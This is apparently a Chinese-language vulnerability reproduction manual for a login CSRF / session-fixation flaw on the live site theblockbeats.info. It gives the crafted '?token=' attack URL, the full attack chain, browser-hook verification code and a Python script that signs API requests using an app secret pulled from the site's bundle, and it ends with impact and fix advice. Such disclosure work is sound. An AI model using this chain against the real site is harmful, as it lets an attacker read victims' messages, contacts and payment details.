# BlockBeats www `?token=` 会话固定 / login CSRF —— 复现手册

## 0. 结论一句话
`https://www.theblockbeats.info/<任意页>?token=<攻击者JWT>` 被打开后，前端把 query 里的 token
直接写进 cookie `token`（host-only、Path=/、**非 HttpOnly、非 Secure**、expires=9999），
随后 `history.replaceState` 抹掉 query，页面自动以该 token 调 `api.blockbeats.cn/v2/user/userInfo`
完成登录。→ 受害者被登录成攻击者账号（login CSRF / 会话固定），且会**覆盖**浏览器原有 token。

## 1. 前置条件
- 攻击者有一个有效 token：站点可自助注册
  `POST https://api.blockbeats.cn/v2/user/register`（可收码邮箱），响应 `data.token`；
  或用自己的账号正常登录，从 cookie/响应头取 token。
- 受害者的浏览器能打开 www 并完成水合（需能加载 www 静态资源）。
- 受害者**不需要已登录**（未登录时同样被写入会话）。

## 2. 攻击链
| 步骤 | 发生什么 |
|---|---|
| 1 | 受害者打开 `https://www.theblockbeats.info/?token=<ATTACKER_JWT>` |
| 2 | Nuxt 挂载时执行前端 `handleTwitterCallback`：读 `route.query.token` |
| 3 | `document.cookie = "token=<JWT>; path=/; expires=Fri, 31 Dec 9999 23:59:59 GMT"` （无 HttpOnly/Secure） |
| 4 | `history.replaceState({}, "", "/")` → 地址栏 query 被抹掉，受害者无感 |
| 5 | 页面 axios 默认头 `token: <cookie token>` → `GET https://api.blockbeats.cn/v2/user/userInfo` |
| 6 | 回 `{"code":0,"msg":"登录成功",...}`，`localStorage.BB_USER` 变成攻击者账号 |
| 7 | 受害者之后的发帖/评论/收藏/绑定/支付等操作全部记到攻击者账号上，攻击者可读 |

任意内容页路径同样触发（实测 `/flash/<id>?token=`、`/news/...`）。
`/oauth?token=` 与 `/wxcallback?token=` **不**触发；`m.theblockbeats.info` 全路径 302 到 www。

## 3. 浏览器侧复现（真实浏览器 + CDP 钩子）
不建议 headless，且必须等水合（实测 10–14s）。要点：

```python
# 伪代码要点（CDP）：
# Page.addScriptToEvaluateOnNewDocument 注入钩子
JS = r'''
(() => {
  const orig = Object.getOwnPropertyDescriptor(Document.prototype, 'cookie');
  Object.defineProperty(document, 'cookie', {
    get(){ return orig.get.call(document); },
    set(v){ (window.__cklog = window.__cklog||[]).push(v); return orig.set.call(document, v); }
  });
  const rs = history.replaceState.bind(history);
  history.replaceState = function(...a){ (window.__rslog=window.__rslog||[]).push(a); return rs(...a); };
  const xo = XMLHttpRequest.prototype.open;
  XMLHttpRequest.prototype.open = function(m,u){ (window.__xhrlog=window.__xhrlog||[]).push(m+' '+u); return xo.apply(this,arguments); };
})();
'''
```

判定代码：

```python
cookie_log = evaluate("window.__cklog || []")
rs_log     = evaluate("window.__rslog || []")
href       = evaluate("location.href")
all_cookie = Network.getAllCookies()      # 取 name=='token'
bb_user    = evaluate("localStorage.getItem('BB_USER')")
assert any('token=' in c for c in cookie_log)
assert href == 'https://www.theblockbeats.info/'          # query 已被抹掉
assert tok['httpOnly'] is False and tok['secure'] is False and tok['path'] == '/'
assert json.loads(bb_user)['id'] == ATTACKER_ID
```

覆盖性验证（关键，别省）：先用 `Network.setCookie` 预置
`token=VICTIMSESSION3245; domain=www.theblockbeats.info; path=/`，
再打开同一条 URL，最终 `token` 值应为注入的 JWT，且 userInfo 仍 `code=0`。

## 4. 服务端侧独立复现（可选，用于证明"服务端只认 token"）
`api.blockbeats.cn` 需要 X-* 签名（appKey/secret 可从 web bundle 复现，见 kb
`blockbeats-前端-api-签名方案可从-bundle-复现-appkey-secret-硬编码-token`）。

```python
# verify_token.py  —— 仅只读验证：确认 token 头被服务端采信
import hmac, hashlib, json, secrets, string, time, urllib.request

BASE, SECRET, APPKEY = "https://api.blockbeats.cn", "<APP_SECRET_FROM_BUNDLE>", "bb_demo_app"
TOKEN = "<ATTACKER_JWT>"

def sign(method, path, ts, nc, m):
    msg = f"{method.upper()}|{path}|{ts}|{nc}|{m}"
    return hmac.new(SECRET.encode(), msg.encode(), hashlib.sha256).hexdigest()

def user_info(token):
    path = "/v2/user/userInfo"
    ts = str(int(time.time() * 1000))
    nc = "".join(secrets.choice(string.ascii_letters + string.digits) for _ in range(16))
    req = urllib.request.Request(BASE + path, method="GET", headers={
        "X-App-Key": APPKEY, "X-Timestamp": ts, "X-Nonce": nc,
        "X-Signature": sign("GET", path, ts, nc, ""),
        "X-Encrypt": "false", "token": token,
    })
    op = urllib.request.build_opener(urllib.request.ProxyHandler({}))   # 必须绕过本机代理
    return json.loads(op.open(req, timeout=20).read())

if __name__ == "__main__":
    print(user_info(TOKEN))            # 期望 {"code":0,"msg":"登录成功",...}
    print(user_info("TESTTOKEN123"))   # 对照：{"code":10004,"msg":"token 数据不存在"}
```

## 5. 判据 / 阴性对照（缺一不可）
1. cookie 钩子或 `Network.getAllCookies` 出现 `token=<JWT>`，`httpOnly=false secure=false path=/`；
2. `location.href` 不再含 `?token=`；
3. `/v2/user/userInfo` 返回 `code:0`，`localStorage.BB_USER.id == 攻击者 id`。

| 对照 | 期望 |
|---|---|
| `GET /`（无 token） | 0 次 cookie 写入、无 token cookie、无 userInfo 请求 |
| `?token=BBFIXINVALID3245` | cookie 会被写入，但 userInfo `{"code":10004,"msg":"token 数据不存在"}`，无 BB_USER |
| 预置 `token=VICTIMSESSION3245` 再打 | 最终 token 被覆盖为注入 JWT，userInfo 仍 code 0 |

## 6. 失败常见原因
- **headless/过早读状态**：逻辑在水合挂载时执行，实测 10–14s；需真实浏览器 + 等 `$nuxt`/`__vue__` 就绪。
- **走代理**：该环境访问 api.blockbeats.cn 常 TLS unexpected_eof，需 `--noproxy '*'` / `trust_env=False`。
- **入口选错**：`/oauth?token=`、`/wxcallback?token=` 不触发；`m.*` 全 302 到 www。
- **JWT 无效/过期**：cookie 能写但 userInfo 非 0（10004 分支），是阴性对照而非漏洞成立。

## 7. 影响与修复
影响：login CSRF / 会话固定。受害者在"以为是自己的账号"里输入的内容（草稿、私信、联系方式、
甚至支付信息）全部归属攻击者账号，攻击者可直接读取；也可用于把受害者操作嫁接到攻击者账号做
取证污染/社工（"你的稿件已发布在我的账号里"）。
修复：前端不得从 URL 直读 token 写 cookie；第三方回调应改为 `code` 服务端换 token + 一次性票据；
cookie 加 HttpOnly/Secure/SameSite，且登录态写入必须绑定当前会话（或要求二次确认）。